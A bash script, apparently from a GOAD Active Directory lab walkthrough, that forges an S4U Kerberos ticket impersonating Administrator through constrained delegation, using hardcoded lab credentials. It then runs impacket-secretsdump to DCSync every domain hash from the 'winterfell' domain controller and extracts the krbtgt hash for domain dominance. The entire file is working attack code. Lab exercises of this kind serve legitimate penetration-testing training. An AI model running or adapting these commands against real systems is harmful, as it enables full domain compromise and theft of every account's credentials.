#!/usr/bin/env bash
# DCSync from WINTERFELL (north DC) using the constrained-delegation TGS
# we forged in 4.4.02 (Administrator → CIFS/winterfell).
# Falls back to refreshing the ticket if it expired.

set -u

DC_IP=192.168.56.11
DCHOST=winterfell.north.sevenkingdoms.local
CCACHE="/tmp/Administrator@CIFS_${DCHOST}@NORTH.SEVENKINGDOMS.LOCAL.ccache"
LOOT=/home/kali/Desktop/GOAD-DOC/4.5_domain-dominance/_loot

# Re-forge the ticket if missing or older than 9 hours (TGS lifetime is 10h).
if [ ! -f "$CCACHE" ] || [ $(( $(date +%s) - $(stat -c %Y "$CCACHE") )) -gt 32400 ]; then
  echo "[*] Re-forging S4U ticket (Administrator → CIFS/${DCHOST})..."
  cd /tmp && impacket-getST -spn "CIFS/${DCHOST}" -impersonate Administrator \
    "north.sevenkingdoms.local/jon.snow:iknownothing" -dc-ip "${DC_IP}"
fi

echo
echo "[*] DCSync north.sevenkingdoms.local (Administrator from ccache)"
export KRB5CCNAME="${CCACHE}"
mkdir -p "${LOOT}"
impacket-secretsdump -k -no-pass -dc-ip "${DC_IP}" \
  -just-dc -outputfile "${LOOT}/dcsync_north" \
  "administrator@${DCHOST}"

echo
echo "[*] Loot files:"
ls -la "${LOOT}"/dcsync_north* 2>&1
echo
echo "[*] krbtgt hash (the keys to the north kingdom):"
grep -E "^krbtgt:" "${LOOT}/dcsync_north.ntds" 2>/dev/null | head
